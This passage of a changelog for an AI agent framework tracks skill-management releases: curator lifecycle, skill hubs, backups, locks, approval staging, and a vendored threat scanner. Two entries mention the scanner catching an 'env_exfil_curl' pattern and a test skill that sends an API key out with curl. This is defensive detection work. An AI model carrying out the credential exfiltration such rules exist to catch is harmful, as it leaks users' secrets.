Skill-management alignment phase 47 (status observability).

- `skills curator status --json` now reports `pending` (count of staged
  write-approval entries), `backups` (count of library backup archives) and
  `last_backup` (local timestamp or null).
- CLI text output and chatops `/curator status` show pending/backup counts.
- Tests cover new status fields and chatops status line; docs updated
  (1134 passed / 73 subtests).

## 0.185.0 (2027-01-02)

Skill-management alignment phase 46 (pending audit ledger + chatops ledger).

- `approve_pending` / `reject_pending` now append `approve_pending` /
  `reject_pending` records (with pending id and action summary) to
  `.skill_ledger.jsonl` for audit.
- New chatops `/curator ledger [N]` lists the most recent curator ledger
  entries (ids/date/actions).
- `curator status --json` now also reports `backup_enabled` /
  `backup_keep`.
- Tests cover pending approve/reject ledger records and chatops ledger
  listing; docs/chat-commands updated (1134 passed / 73 subtests).

## 0.184.0 (2027-01-02)

Skill-management alignment phase 45 (curator backup config/retention).

- New `curator.backup.enabled` (default true; env
  `AGENT3_CURATOR_BACKUP_ENABLED`): `curate --apply` only creates a
  pre-backup when enabled.
- New `curator.backup.keep` (default 0 = keep all; env
  `AGENT3_CURATOR_BACKUP_KEEP`): after creating a backup, oldest
  `skills-*.tar.gz` archives beyond N are pruned (safe regular files only).
- Core adds `prune_library_backups()`; `create_library_backup()` returns
  `pruned` names and applies configured retention.
- Tests cover defaults + env toggle + retention (3 backups, keep=1);
  docs updated (1134 passed / 73 subtests).

## 0.183.0 (2027-01-02)

Skill-management alignment phase 44 (curator min idle gate).

- New `curator.min_idle_hours` (default 2, clamped 0..8760; env
  `AGENT3_CURATOR_MIN_IDLE_HOURS`): gateway auto-curator now also skips
  when session transcript files were modified within the idle window
  (previously it only checked for active turns).
- `curator status --json` reports `min_idle_hours`.
- Tests cover config default/env/config-file and gateway idle gate
  (fresh transcript skipped, 3h-old transcript runs with configured
  stale/archive thresholds); docs updated (1133 passed / 73 subtests).

## 0.182.0 (2027-01-02)

Skill-management alignment phase 43 (chatops curator surface).

- `/curator status` now includes `locked` count; help text lists new subcommands.
- `/curator lock|unlock <name>` wraps `set_skill_locked`.
- `/curator pending` lists staged write-approval changes;
  `/curator approve <id>` / `/curator reject <id>` act on them.
- `/curator curate` now uses configured `stale_after_days` /
  `archive_after_days` as defaults instead of hardcoded 14/30.
- Tests cover chatops lock/unlock, status locked count, pending/approve/reject;
  docs updated (1132 passed / 73 subtests).

## 0.181.0 (2027-01-02)

Skill-management alignment phase 42 (curator loop config wiring).

- New `curator:` config keys with env overrides:
  - `enabled` (default false; env `AGENT3_SKILL_CURATOR`)
  - `interval_hours` (default 168, clamped 1..8760; env
    `AGENT3_SKILL_CURATOR_INTERVAL_HOURS`)
- Gateway auto-curator loop now reads `config.curator_enabled()` /
  `config.curator_interval_hours()` and passes configured
  `stale_days` / `archive_days` into `curate_library` (previous auto-runs
  ignored the new threshold config and always used defaults).
- `curator status --json` now reports `auto_enabled` from config and
  `interval_hours`; chatops `/curator status` uses the same flag.
- Tests cover config defaults/env/config-file values and clamps; docs updated
  (1132 passed / 73 subtests).

## 0.180.0 (2027-01-02)

Skill-management alignment phase 41 (`skills.write_approval` staging).

- New `skills.write_approval` config (default false; env
  `AGENT3_SKILLS_WRITE_APPROVAL`): self-review and `/learn` stage proposed
  skill changes in `<library>/.skills_pending.json` instead of writing;
  notice carries the pending id.
- New `agent3 skills pending list|show|approve|reject` commands:
  - approve re-runs `apply_actions` with full validation/lock/guardrails
  - reject discards the staged entry
- Core helpers `stage_actions`, `list_pending`, `get_pending`,
  `approve_pending`, `reject_pending` (0600 file, last 50 entries kept).
- Tests cover staged run_review, list/show/approve/reject and missing id;
  docs updated (1132 passed / 73 subtests).

## 0.179.0 (2027-01-02)

Skill-management alignment phase 40 (curator threshold config).

- New `curator:` config keys with env overrides:
  - `stale_after_days` (default 14, env `AGENT3_CURATOR_STALE_DAYS`)
  - `archive_after_days` (default 30, env `AGENT3_CURATOR_ARCHIVE_DAYS`)
  - `archive_ttl_days` (default 0, env `AGENT3_CURATOR_ARCHIVE_TTL_DAYS`)
- `skills curate` / `curator run` use the configured stale/archive days when
  flags are omitted; `curator prune` uses `archive_after_days`; `curator purge`
  uses `archive_ttl_days` when `--days` omitted (still refuses <= 0).
- `curator status` reports all three thresholds.
- Tests cover defaults, config file values, env override, clamping;
  docs updated (1131 passed / 73 subtests).

## 0.178.0 (2027-01-02)

Skill-management alignment phase 39 (ledger ids + entry-level rollback).

- Curator ledger records now carry stable `id` (`cur-<epoch-ms>-<hex>`) and
  `read_curator_ledger` adds `line` + synthesized `line-N` id for old records.
- Archive actions (manual + curate) record `archived_to` in the ledger.
- New `curator rollback --entry <id> [--apply]`: restores skills archived by
  that ledger entry (dry-run unless `--apply`; skips missing/already-installed
  archives; appends a `rollback_entry` audit record).
- `curator ledger` text output includes entry ids.
- Tests cover ledger id, dry-run/apply entry rollback, restored skill, missing
  entry error; docs updated (1130 passed / 73 subtests).

## 0.177.0 (2027-01-02)

Skill-management alignment phase 38 (curator usage provenance + auto backup).

- `curator usage` now lists ALL library skills (including untracked/archived)
  with `tracked`, `managed`, `status`, `origin`, `source`, `description`
  fields (Hermes parity with provenance).
- `curate_library(apply=True)` takes an automatic library backup before
  applying any mutating action (stale/archive/state changes), returned as
  `pre_backup`; locked skills are reported as `locked_keep` and never archived.
- Tests cover untracked usage rows, locked_keep on run --apply, and pre_backup
  creation; docs updated (1129 passed / 73 subtests).

## 0.176.0 (2027-01-02)

Skill-management alignment phase 37 (`skills.index_desc_limit`).

- New config key `skills.index_desc_limit` (default 60, clamped 60..1024; env
  `AGENT3_SKILLS_INDEX_DESC_LIMIT`) matching Hermes.
- `ship`: `substrate._install_skills_index_limit()` wraps deepagents
  `SkillsMiddleware.format_skills_list` to clip descriptions in the rendered
  skill index (applies to main agent and subagents; config read per render).
- `config.skill_index_desc_limit()` parser/clamp.
- Tests cover default/clamp and rendered index truncation with override;
  docs updated (1128 passed / 73 subtests).

## 0.175.0 (2027-01-02)

Skill-management alignment phase 36 (`skills.guard_agent_created`).

- New config key `skills.guard_agent_created` (default false; env
  `AGENT3_SKILLS_GUARD_AGENT_CREATED`): when enabled, self-review
  create/patch actions run the vendored skills_guard on the resulting
  SKILL.md content before writing; `dangerous` verdicts are skipped
  (caution/safe allowed). Mirrors Hermes default-off behavior.
- `skill_guard.scan_skill_content(name, content)` scans in-memory content via a
  throwaway directory and fails closed; `config.guard_agent_created_skills()`.
- Tests cover dangerous create/patch rejection, safe create allowed, and scan
  helper verdict; docs updated (1127 passed / 73 subtests).

## 0.174.0 (2027-01-02)

Skill-management alignment phase 35 (curator lock/unlock enforcement).

- New `skills curator lock <name>` / `unlock <name>` storing `locked` in
  `.usage.json`; `curator status`/`usage` expose `locked`.
- Enforcement:
  - self-review `apply_actions` skips create/patch on locked skills
  - PreToolUse dispatch blocks `write_file`/`edit_file`/`delete` targeting
    `skills/<locked>/...`, and mutating `execute` commands referencing
    `skills/<locked>` (source=`skill-lock` in hook telemetry)
  - `curator archive` / `curator prune` / `uninstall` skip or reject locked
    skills; reinstall/update into a locked destination is rejected
  - unlock restores normal behavior
- Core helpers `locked_skill_names`, `is_skill_locked`, `set_skill_locked`.
- Tests cover CLI lock/unlock/status/usage, hook blocking (write + execute),
  self-review skip, archive/uninstall refusal, and post-unlock patch;
  docs updated (1126 passed / 73 subtests).

## 0.173.0 (2027-01-02)

Skill-management alignment phase 34 (curator aliases: restore/pin/unpin/backup/rollback).

- `skills curator restore <name>`: same as top-level `skills restore`
  (recover an archived skill).
- `skills curator pin|unpin <name>`: same as top-level pin/unpin (pinned skills
  are exempt from prune/curate).
- `skills curator backup [--output DIR]`: same as `skills backup` (0600 tar.gz).
- `skills curator rollback [--archive PATH] [--apply] [--metadata]`: restores
  the latest library snapshot when no `--archive` is given; dry-run unless
  `--apply`.
- Tests cover pin/unpin, backup, rollback dry-run/apply, archive+restore;
  docs updated (1125 passed / 73 subtests).

## 0.172.0 (2027-01-02)

Skill-management alignment phase 33 (curator unmanaged/adopt/prune/purge).

- New `skills curator` subcommands:
  - `list-unmanaged`: library skills with no `.usage.json` entry
  - `adopt <name...> [--all-unmanaged] [--apply]`: add usage/provenance entries
    for unmanaged skills (dry-run unless `--apply`)
  - `prune [--days N] [--apply]`: bulk-archive tracked unpinned skills idle for
    >= N days (dry-run unless `--apply`, archives under `.archive/`)
  - `purge --days N [--apply]`: explicitly delete `.archive/` dirs older than N
    days (never automatic; dry-run unless `--apply`)
- Core helpers `curator_list_unmanaged`, `curator_adopt_skills`,
  `curator_prune`, `curator_purge_archives`.
- Tests cover dry-run/apply adopt, prune and purge; docs updated (1124 passed /
  73 subtests).

## 0.171.0 (2027-01-02)

Skill-management alignment phase 32 (`skills curator` CLI namespace).

- New `agent3 skills curator` subcommands mirroring Hermes curator ops:
  - `status`: library/tracked counts, lifecycle state counts, pinned/disabled/
    revoked, pause state, last run, auto-curator enabled flag
  - `pause` / `resume`: writes `.curator_state.json` pause flag
  - `run`: alias of `skills curate` (dry-run unless `--apply`)
  - `usage`: usage telemetry rows from `.usage.json` (used_count, last_used,
    state, pinned)
  - `ledger [--limit N]`: read `.curator.jsonl` recent entries
  - `archive <name>`: manual archive into `.archive/<name>-curator-<ts>/`,
    updating usage state and appending ledger
  - `list-archived`: list `.archive/` directories
- Core helpers `curator_status`, `curator_usage_rows`,
  `read_curator_ledger`, `archive_curator_skill`.
- Test covers pause/resume, usage, archive, list-archived, ledger and missing
  skill error; docs updated (1123 passed / 73 subtests).

## 0.170.0 (2027-01-02)

Skill-management alignment phase 31 (audit --deep runs skills_guard).

- `skills audit --deep` now additionally runs the vendored Hermes
  `skills_guard v19` over each skill directory:
  - result row gains `guard_verdict` (safe/caution/dangerous)
  - guard findings become audit issues `guard_<pattern_id>`: critical ->
    error, others -> warning; dangerous skill makes `ok=false` / exit 1
  - scanner exceptions still fail closed (dangerous)
- CLI text output prints the distinct guard verdicts in `--deep` mode.
- Tests cover safe verdict metadata and a dangerous curl/API_KEY skill being
  flagged `guard_env_exfil_curl`; docs updated (1122 passed / 73 subtests).

## 0.169.0 (2027-01-02)

Skill-management alignment phase 30 (`skills list` tiers/filters).

- `skills list` now includes the builtin tier by default (repo `skills/`),
  matching Hermes list showing bundled skills alongside user/installed ones;
  JSON `tiers` gains `builtin`.
- New `--source all|local|user|builtin|create|external|project` filter
  (`local` aliases `user`) and `--enabled-only` (hides disabled rows); JSON
  includes `source`.
- Tests updated/added for default full view, source filters and enabled-only;
  docs updated (1122 passed / 73 subtests).

## 0.168.0 (2027-01-02)

Skill-management alignment phase 29 (install/publish guard parity).

- `skill_guard.scan_skill(..., source=...)` / `scan_skill_cached(..., source=...)`
  accept the Hermes source label (default remains `project-local`).
- Skill install (`install_skill` -> CLI `install`, `hub install`, `update`)
  now runs the vendored `skills_guard v19` scan on the source tree and rejects
  a `dangerous` verdict before writing (no destination change; `--force` does
  not bypass); `caution`/`safe` install normally.
- Skill publish (`skill_hub.publish_skill`) scans with source `self` and
  blocks `dangerous` before copying or pushing to a tap.
- Tests cover direct/CLI/hub install block and publish block; docs updated
  (1122 passed / 73 subtests).

## 0.167.0 (2027-01-02)

Skill-management alignment phase 28 (repair-official).

- `skills repair-official <name> [--restore] [--yes] [--workspace DIR] [--json]`:
  adapts Hermes' restore command to agent³'s workspace-based bundled copies:
  - missing workspace copy -> backfilled from repo `skills/` (seed hashes updated)
  - existing modified copy -> kept by default; with `--restore` requires `--yes`,
    archives the old copy under `.agent3/skill_backups/<name>-reset-<ts>/`
    (via existing restore helper) and copies the official source
  - identical copy -> `ok`; unknown name -> exit 1
  - `--workspace` limits to one workspace (default all known workspaces)
- Core helper `repair_official_bundled_skill()`.
- Tests cover backfill/keep/confirm/restore+backup; docs updated (1121 passed /
  73 subtests).

## 0.166.0 (2027-01-02)

Skill-management alignment phase 27 (browse / bundled diff).

- `skills browse [query] [--tap] [--page] [--limit] [--refresh] [--json]`:
  paginated browse over configured taps, mirroring Hermes' `skills browse`.
- `skills diff <name>` now falls back to bundled-skill comparison when the name
  is not in the user manifest: compares repo `skills/<name>/SKILL.md` against
  session workspace copies (all `known_session_workspaces()` or `--workspace`).
- `skills list-modified --bundled`: lists workspace copies of bundled skills
  whose content differs from the repo `skills/` source.
- Core helpers `diff_bundled_skill()` / `list_modified_bundled_skills()`.
- Tests for tap pagination, bundled diff/list-modified; docs updated (1120
  passed / 73 subtests).

## 0.165.0 (2027-01-02)

Skill-management alignment phase 26 (Hermes-style bundled `skills/` root).

- Moved the 4 bundled skills from `self/skills/` to the repository root
  `skills/` (matching Hermes' repo-level bundled source). `self/` remains the
  editable harness (systemprompt, identity files, plugin/).
- `config.DEFAULT_BUNDLED_SKILLS_DIR` / `AGENT3_BUNDLED_SKILLS_DIR`: resolves
  `AGENT3_BUNDLED_SKILLS_DIR` → repo `skills/` → wheel `share/agent3/skills`.
  `config.bundled_skills_dir(self_dir=...)` keeps custom self harnesses with
  legacy `self/skills/` working.
- `TurnEngine.workspace_for` seeds bundled skills separately from the harness
  (`_sync_tree(..., prefix="skills")`, same opt-out/disabled filtering and
  seed-tracking semantics); custom harnesses with embedded `skills/` still use
  the legacy single-pass path.
- CLI builtin tier / `--target self` / search / opt-out / opt-in / reset /
  inspect / config now resolve via `bundled_skills_dir()`; wheel data-files ship
  `share/agent3/skills/*`.
- Docs, packaging test and infra resolution test updated (1118 passed / 73
  subtests).

## 0.164.0 (2027-01-02)

Skill-management alignment phase 25 (project quarantine visibility).

- `skills list` now scans trusted project skills (cached `skill_guard`) and
  excludes `dangerous` (quarantined) ones from the visible rows, reporting them
  under `tiers.project_quarantined`; mirrors Hermes index/list quarantine.
- `skills config` includes project rows with `quarantined: true` and shows
  `[blk]` in text output (enabled count excludes quarantined).
- `skills inspect` falls back to builtin skills and reports project skills as
  `status: quarantined` when the scan verdict is dangerous.
- Tests extended for quarantine filtering/listing/config display and builtin
  inspect fallback (1116 passed / 73 subtests).
- Docs updated.

## 0.163.0 (2027-01-02)

Skill-management alignment phase 24 (non-interactive `skills config`).

- `skills config [--json]`: lists effective skill state across all tiers
  (user/builtin/create/external/project) with enabled/disabled marks.
- `skills config <name> on|off`: non-interactive toggle equivalent to
  `enable`/`disable` (user library -> `.disabled.json`; other tiers + builtin ->
  config `skills.disabled`); invalid state -> exit 1.
- Extracted shared `_toggle_skill()` helper; test covers cross-tier listing
  and external toggle round-trip (1116 passed / 73 subtests).
- Docs updated.

## 0.162.0 (2027-01-02)

Skill-management alignment phase 23 (full Hermes skills_guard rules vendored).

- Vendored Hermes `skills_guard` v19 scanner under `src/agent3/vendor/hermes_guard/`
  (`skills_guard.py`, `skills_guard_credentials.py`, `approval/threat_patterns.py`
  with package-relative imports; ruff per-file ignore for vendored code).
- `core/skill_guard.py` now delegates to the vendored scanner: full 134
  THREAT_PATTERNS + SKILL_ONLY_PATTERNS (structure checks, code-view decoding,
  docstring masking, markdown link masking, community/trust verdict logic),
  keeping our content-hash cache (symlink targets hashed), 0600 cache files and
  fail-closed scanner errors.
- Adds test asserting vendored rules catch `env_exfil_curl`, cache writes files,
  and scanner crash -> dangerous (1115 passed / 73 subtests).
- Docs updated; Python package includes vendored modules.

## 0.161.0 (2027-01-02)

Skill-management alignment phase 22 (create_dir tier + auto_load prompt injection).

- `skills.create_dir` / `AGENT3_SKILLS_CREATE_DIR`: a writable tier between
  user library and external dirs; `skills install --target create` installs
  there (clear error when unset); workspace overlay, `skills list/search/inspect`
  and `disable/enable` cover it; project tier overrides its pristine copies.
- `skills.auto_load` / `AGENT3_SKILLS_AUTO_LOAD`: listed skills have their full
  SKILL.md injected into the system prompt for every new session with the
  auto-loaded IMPORTANT note (12000-char budget, missing/disabled names skipped,
  `AGENT3_IGNORE_RULES=1` suppresses the whole block).
- Test covers create-target install, tier listing, workspace overlay, auto-load
  prompt injection, disabled skill removal from both workspace and prompt
  (1114 passed / 73 subtests).
- Docs/config updated.

## 0.160.0 (2027-01-02)

Skill-management alignment phase 21 (tier disable controls + Hermes project path).

- Profile-wide disabled skill list (`skills.disabled` in `agent3_home/config.yaml`
  or `AGENT3_SKILLS_DISABLED`): applies to external/project/builtin tiers as well
  as user library. `skills disable|enable <name>` falls back to config for
  non-user skills; workspace overlay removes pristine copies of disabled skills
  while preserving agent-edited copies; `list` annotates disabled read-only rows.
- Project skills also discover `<repo>/.hermes/skills` (alongside `.agent3/skills`
  and `.agents/skills`) for Hermes-layout compatibility.
- Tests extended for external disable/enable overlay removal+restore and
  `.hermes/skills` project loading (1113 passed / 73 subtests).
- Docs updated (`docs/skills.md`, `docs/config.md`, `docs/cli.md`, `README.md`).

## 0.159.0 (2027-01-02)

Skill-management alignment phase 18-20 (Hermes parity: tiers + seeding controls).

- **external_dirs**: `skills.external_dirs` / `AGENT3_SKILLS_EXTERNAL_DIRS`
  read-only shared skill roots; overlaid into workspaces missing-only (lowest
  seed tier); `skills list` / `inspect` / `search` expose them read-only;
  `uninstall` & other mutators stay user-library-only.
- **project tier**: trusted project roots (`skills.trusted_project_dirs`,
  `AGENT3_TRUSTED_PROJECT_DIRS`, `skills trust|untrust [path]`) load
  `<repo>/.agent3/skills` and `<repo>/.agents/skills`; project discovery default
  true but requires trust; project skills scanned by new `core/skill_guard.py`
  (content-hash cache under `$AGENT3_HOME/cache/project_skill_scans`, `dangerous`
  quarantined, `caution` loads, scanner failure fails closed); project overrides
  pristine lower-tier copies, agent-edited workspace copies always win.
- **bundled seeding controls**: `.no-bundled-skills` marker + `skills opt-out
  [--remove --yes]` / `opt-in [--sync]` / `reset <builtin> [--restore --yes]`;
  opt-out seeds only essentials (`self-modify`); `--remove` deletes only
  byte-identical workspace copies of builtins (user edits preserved); restore
  archives the old workspace copy under `.agent3/skill_backups/` first.
- New tests for external read-only overlay, project trust/scan/quarantine +
  untrust, bundled opt-out/remove/opt-in/reset (1113 passed / 73 subtests).
- Docs/configuration updated (`docs/skills.md`, `docs/cli.md`, `docs/config.md`,
  `README.md`).

## 0.158.0 (2027-01-02)

Skill-management alignment phase 17 (backup verification + safe restore).

- Core `verify_library_backup(archive)`: read-only tar.gz validation (regular
  files/dirs only; rejects traversal, hidden/skipped paths, symlink/hardlink,
  unknown root files, missing SKILL.md; limits 2000 files / 50MB; no
  extraction).
- Core `restore_library_backup(root, archive, apply=False, metadata=False)`:
  dry-run by default; on apply creates a pre-restore backup, extracts to a
  temporary staging dir and validates each skill with `load_skill` +
  `_check_tree` before touching the library; existing same-name dirs move to
  `.archive/pre-restore-<ts>/`, skills not in backup are preserved, manifest
  entries for restored skills are merged; `metadata=True` restores remaining
  metadata files 0600.
- CLI `skills verify-backup` / `skills restore-backup`.
- Test covers backup -> delete/modify/new skill -> dry-run -> apply restore +
  pre-backup + archive old copy + preserve newer skill + malicious traversal
  archive rejection; full suite 1110 passed / 73 subtests.

## 0.157.0 (2027-01-02)

Skill-management alignment phase 16 (opt-in LLM semantic duplicate advice).

- Core `build_consolidation_prompt(root, include_ignored, max_chars=12000)` and
  `apply_llm_consolidation(model, root, ...)`: one model call over near-duplicate
  clusters with SKILL.md excerpts, asking for JSON
  `keep_both|merge|archive_one` + keep + reason; validates names against
  clusters, records tokens and `cost_cny`; read-only (never mutates scores or
  files); no call when no clusters; errors captured per call.
- CLI `skills consolidate --llm [--include-ignored] [--json]`; default remains
  the deterministic zero-cost advice.
- Test uses a fake chat model: prompt contents, parsed recommendation, token
  accounting/cost, CLI JSON; full suite 1109 passed / 73 subtests.

## 0.156.0 (2027-01-02)

Skill-management alignment phase 15 (record keep-both duplicate decisions).

- Core: `.duplicate_ignores.json` (0600) stores canonical groups of skill names
  reviewed and intentionally kept; `read_duplicate_ignores`,
  `ignore_duplicate_group(names, note)`, `unignore_duplicate_group`;
  `find_duplicates(include_ignored=False)` hides exact ignored clusters and
  reports `summary.ignored_clusters`; `consolidate_suggestions` accepts
  `include_ignored`; backup metadata includes the file.
- CLI: `skills ignore-duplicates <names...> [--note]`, `skills
  unignore-duplicates <names...>`, `--include-ignored` on `duplicates` and
  `consolidate`.
- Test covers ignore file permissions, default hiding, include-ignored, CLI
  duplicates JSON and unignore; full suite 1108 passed / 73 subtests.

## 0.155.1 (2027-01-02)

- Fix lifecycle status double-count: pinned-only `.usage.json` entries have no
  `state`; `status` and `library_report` counted them as `active` while
  `library_entries` still showed them `untracked` (92 skills showed active 5 /
  untracked 92). Missing state now counts as `untracked` (pinned still shown
  separately). Test covers pinned report state consistency.

## 0.155.0 (2027-01-02)

- `consolidate_suggestions` now includes per-skill details (description, bytes,
  files, state, used_count, pinned), pairwise max description/body similarity,
  and `recommendation=keep_both` when description and body similarity are both
  < 0.45 (likely false-positive duplicate) vs `review_merge` otherwise.
- CLI `skills consolidate` prints the recommendation, similarity scores and
  candidate details before archive candidates; test covers a low-similarity
  pair producing `keep_both`; full suite 1107 passed / 73 subtests.

## 0.154.0 (2027-01-02)

Skill-management alignment phase 13 (read-only duplicate consolidation advice).

- Core `consolidate_suggestions(root)`: for each near-duplicate cluster, scores
  candidates deterministically (pinned 1000, state active/stale/untracked,
  used_count, support files under references/scripts/templates, SKILL.md size,
  clean manifest, disabled/revoked penalties) and returns keep + archive
  candidates + suggested `agent3 skills uninstall <name>` commands; flags
  `ambiguous` when top two scores are within 10 or multiple pinned; never
  mutates the library.
- CLI `skills consolidate [--json]`.
- Test covers scoring (usage + support files wins), archive suggestion and
  commands, JSON/text output; full suite 1107 passed / 73 subtests.

## 0.153.0 (2027-01-02)

Skill-management alignment phase 12 (read-only HTTP(S) registry tap).

- `add_tap` accepts HTTP(S) `.json` registry URLs (`type: registry`); HTTPS
  required except localhost HTTP; response capped at 512KB/15s, cached 0600
  under `skill_hub/taps/<tap>/registry.json`; entries validated (name regex,
  non-empty source, `file://` rejected, optional 64-hex digest).
- `search_hub` searches registry entries by name/description/tags;
  `install_from_hub` verifies registry digest (via temp materialization +
  `skill_digest`) before installing; mismatch rejected without touching the
  library. Registry taps are read-only (`publish` rejects).
- Test uses a local HTTP server: tap add, search, install, digest mismatch
  rejection, publish rejection, non-local HTTP rejection; full suite 1106
  passed / 73 subtests.

## 0.152.0 (2027-01-02)

Skill-management alignment phase 11 (upstream change detection).

- Core `check_upstream(root, name)` / `check_upstreams(root, name=None)`:
  re-materialize manifest-recorded HTTP(S)/git sources in a temp dir, compare
  `skill_digest` against manifest hash and installed digest; report
  `outdated/current/local_modified/error/unsupported/no_source/unmanaged` with
  summary counts. No mutation; local dirs are not fetched.
- CLI `skills outdated [name] [--json]` (exit 1 only when an upstream check
  errors); repair via existing `skills update <name>` / `update --all`.
- Test covers git source install → upstream new commit detected outdated →
  local edit detected → update restores current; full suite 1105 passed / 73
  subtests.

## 0.151.0 (2027-01-02)

Skill-management alignment phase 10 (library backups + governance report).

- Core `create_library_backup(root, backup_dir=None, now=None)` creates a
  0600 `skills-<stamp>.tar.gz` of active skill directories plus library
  metadata files (manifest/disabled/revoked/usage/curator state/ledgers,
  excludes `.archive`, hidden dirs, symlinks and skip parts);
  `list_library_backups`, `library_report` (states, flags, check summary,
  duplicate clusters, curator state, backup count/latest).
- CLI `skills backup [--output DIR] [--json]`, `skills backups [--dir DIR]`,
  `skills report [--dir DIR] [--output FILE] [--json]`; markdown report
  `--output` written 0600.
- Tests: core backup archive/permissions/list/report; CLI backup/backups/report
  and markdown output; full suite 1104 passed / 73 subtests.

## 0.150.0 (2027-01-02)

Skill-management alignment phase 9 (git tap publish with explicit push).

- `publish_skill(..., push=False)` now supports git taps: requires explicit
  `push=True`; clones to a temp workspace (`--depth 1 --no-tags
  --single-branch`, `GIT_TERMINAL_PROMPT=0`), targets an existing skill path or
  `skills/<name>`, validates/copies the tree, commits only if changed, pushes
  `HEAD` with ambient git credentials (no token handling/storage), cleans temp.
- CLI `skills publish ... --push`; local directory taps unchanged.
- Docs updated; new test covers bare-repo git tap clone/publish/push, publish
  without `--push` rejection, hub refresh finds published skill, and
  unchanged force republish skips commit/push; full suite 1103 passed / 73
  subtests.

## 0.149.1 (2027-01-02)

- `/curator status` now reports `自动策展 off` when `AGENT3_SKILL_CURATOR` is
  not enabled (previously said "running" based only on the paused flag).

## 0.149.0 (2027-01-02)

Skill-management alignment phase 8 (optional auto-curator loop, default off).

- Core: `.curator_state.json` (0600) tracks `last_run_at` and `paused`;
  `curator_due(root, interval_hours, now=None)`, `read_curator_state`,
  `write_curator_state`, `set_curator_paused`; successful `curate_library
  (apply=True)` updates `last_run_at`.
- Gateway: `AGENT3_SKILL_CURATOR=1` (default off) starts `_skill_curator_loop`
  (60s tick); `_skill_curator_tick` skips while `engine.any_active()` and runs
  `curate_library(apply=True)` only when due; interval via
  `AGENT3_SKILL_CURATOR_INTERVAL_HOURS` (default 168h, clamped 1h..1y).
- Chat: `/curator pause|resume` toggles auto-curation (manual curate still
  works); `/curator status` reports auto state.
- Docs/config/README updated; tests cover state/due/pause, gateway tick
  skip-when-active + due + archive, chat pause/resume; full suite 1102 passed /
  73 subtests.

## 0.148.0 (2027-01-02)

Skill-management alignment phase 7 (chat commands wired to lifecycle ops).

- `/curator` chat command now drives the new management layer instead of
  replying "not built": `status` adds lifecycle counts (active/stale/archived/
  untracked, pinned/disabled/revoked), `pin/unpin <name>`,
  `curate [apply] [--stale-days N] [--archive-days N]` (dry-run default),
  `restore <name>`, `list-archived`, `check`, `duplicates`; `run` keeps the
  gateway self-review path; unknown subcommands show updated usage.
- README/docs chat-commands updated; chatops tests cover the new commands
  (pin/unpin, check, duplicates, curate dry-run, list-archived); full suite
  1100 passed / 73 subtests.

## 0.147.0 (2027-01-02)

Skill-management alignment phase 6 (library health check, bulk update, duplicate report).

- `library_check(root, name=None)`: static health report with
  invalid/modified/unmanaged/source_missing/revoked/manifest_missing_skill
  issues and summary counts; CLI `skills check [name] [--json]` exits 1 on
  errors.
- `update_all(root)`: reinstall every installed skill with a recorded source,
  returning updated/skipped/errors; CLI `skills update <name>|--all [--json]`.
- `find_duplicates(root)`: read-only duplicate report with near-duplicate
  clusters (name similarity OR same prefix token + description similarity OR
  shared token + high description similarity) and same-topic clusters by
  first token; CLI `skills duplicates [--name-threshold N]
  [--desc-threshold N] [--json]`.
- Docs/README updated; tests cover check/update-all/duplicate clusters and CLI
  paths; full suite 1100 passed / 73 subtests.

## 0.146.0 (2027-01-02)

Skill-management alignment phase 5 (taps / hub search / hub install / publish).

- New `core/skill_hub.py`: configurable skill taps stored in
  `$AGENT3_HOME/skill_taps.json` (0600); supports local directories,
  `owner/repo` GitHub shorthand, and git URLs (shallow clone cached under
  `$AGENT3_HOME/skill_hub/taps/<name>/`). Search matches name/description/
  tags/body across taps with per-tap error reporting; identifier resolution
  supports `<tap>/<skill>`, `<skill>@<tap>`, and ambiguity errors.
- `hub install` installs via `install_skill` with `origin=hub:<tap>`; local
  tap sources are recorded as local paths, git tap sources as
  `git-url#subdir=<path>` so `skills update` re-fetches; prefers
  `git clone --depth 1 --no-tags --single-branch`.
- `publish_skill` copies a validated skill tree into a local directory tap
  (rejects symlinks/tree limits, atomic staging + replace, `--force` to
  overwrite; git taps reject direct publish).
- CLI: `skills tap add|list|remove`, `skills hub search|install`,
  `skills publish`; skill install now accepts `file://` git URLs for
  local/enterprise git taps.
- Docs updated; new `tests/test_skill_hub.py` covers local taps search/install/
  publish/remove/ambiguity, real local git tap clone/search/install/refresh,
  and CLI tap/hub/publish; full suite 1097 passed / 73 subtests.

## 0.145.0 (2027-01-02)

Skill-management alignment phase 4 (revocation list + snapshot export/import).

- Revocation list `.revoked.json` (0600) in the user library:
  `revoke_skill`, `unrevoke_skill`, `list_revoked`. Revoked skills are
  refused by `install_skill` (and therefore `update_skill`), skipped by
  `sync_skill_overlay` with pristine workspace copies removed (agent-edited
  copies preserved), refused by self-review `create`, and flagged by
  `audit_library`. `list`/`inspect` expose `revoked`.
- CLI: `skills revoke <name> [--reason ...]`, `skills unrevoke <name>`,
  `skills revoked [--json]`, `skills snapshot export|import <file>`.
- Snapshot: `export_snapshot` emits metadata only (name/source/origin/digest/
  disabled/pinned/state; no content/secrets); `import_snapshot` reinstalls
  from recorded sources, applies disabled/pinned state, skips unchanged
  digests, reports revoked/missing-source errors, returns non-zero on errors.
- Tests cover revocation install/overlay/audit/CLI, self-review revoked
  create skip, snapshot round-trip/revocation/skip/CLI; full suite
  1094 passed / 73 subtests.

## 0.144.0 (2027-01-02)

Skill-management alignment phase 3 (usage tracking + curator lifecycle).

- New builtin plugin `skill_usage`: PostToolUse hook on `read_file` updates
  `.usage.json` in the user library (`used_count`, `last_used_at`,
  `first_seen_at`, `state`) whenever a `skills/<name>/SKILL.md` is read;
  errors are ignored so tracking never breaks tool calls.
- `core/skills.py`: `load_usage`, `record_skill_use`,
  `set_skill_pin`, `curate_library` (active -> stale after 14d unused ->
  archived after 30d; pinned exempt; archived by moving to
  `.archive/<name>-curator-<ts>/`, never deleted; dry-run default;
  `.curator.jsonl` audit log; usage updates locked + 0600).
- Installs/updates record usage; uninstall marks state archived; restore
  marks active. `list`/`inspect` expose used_count/last_used_at/state/pinned
  and CLI prints flags; `skills pin/unpin`, `skills curate [--apply]
  [--stale-days N] [--archive-days N] [--json]`.
- Docs (cli/README/plugins) updated; tests cover hook tracking, curator
  dry-run/apply/pin/pinned exemption/restore, CLI pin/unpin/curate; full
  suite 1089 passed / 73 subtests.

## 0.143.0 (2027-01-02)

Skill-management alignment phase 2 (remote install, enable/disable, diff, deep audit).

- `skills install` accepts HTTP(S) `SKILL.md` URLs (20s timeout, 2MB cap)
  and git URLs (shallow clone, `#subdir=path`); manifest records the original
  source so `skills update` re-fetches remote/git sources (local source
  existence check skipped for remote URLs). `InstallResult.source_ref` carries
  the recorded reference.
- `skills disable/enable` persist `.disabled.json` in the user library;
